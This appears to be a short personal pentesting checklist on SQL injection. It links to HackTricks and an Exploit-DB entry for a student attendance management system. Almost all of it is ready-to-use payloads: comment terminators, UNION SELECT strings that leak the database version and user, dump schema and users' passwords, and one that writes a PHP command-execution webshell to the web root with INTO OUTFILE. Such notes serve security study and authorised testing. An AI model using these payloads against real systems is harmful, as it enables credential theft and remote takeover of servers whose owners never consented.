- [ ] https://hacktricks.wiki/en/pentesting-web/sql-injection/index.html
#### check
- [ ] `-- //` 
- [ ] `-- -` 
- [ ] `#`
- **UNION-based payloads**
    - [ ] `' ORDER BY 1-- //`
        
    - [ ] `%' UNION SELECT 'a1', 'a2', 'a3', 'a4', 'a5' -- //`
        
        ![[ea22efd151702bc1e7f98176b6f61dce-union2a.png]]
    - [ ] `%' UNION SELECT null, database(), user(), @@version, null -- //`
    - [ ] `' union select null, table_name, column_name, table_schema, null from information_schema.columns where table_schema=database() -- //`
    - [ ] `' UNION SELECT null, username, password, description, null FROM users -- //`
    - [ ] `' UNION SELECT "<?php system($_GET['cmd']);?>", null, null, null, null INTO OUTFILE "/var/www/html/tmp/webshell.php" -- //`
- Student Attendance Management System 1.0
	- [ ] https://www.exploit-db.com/exploits/48989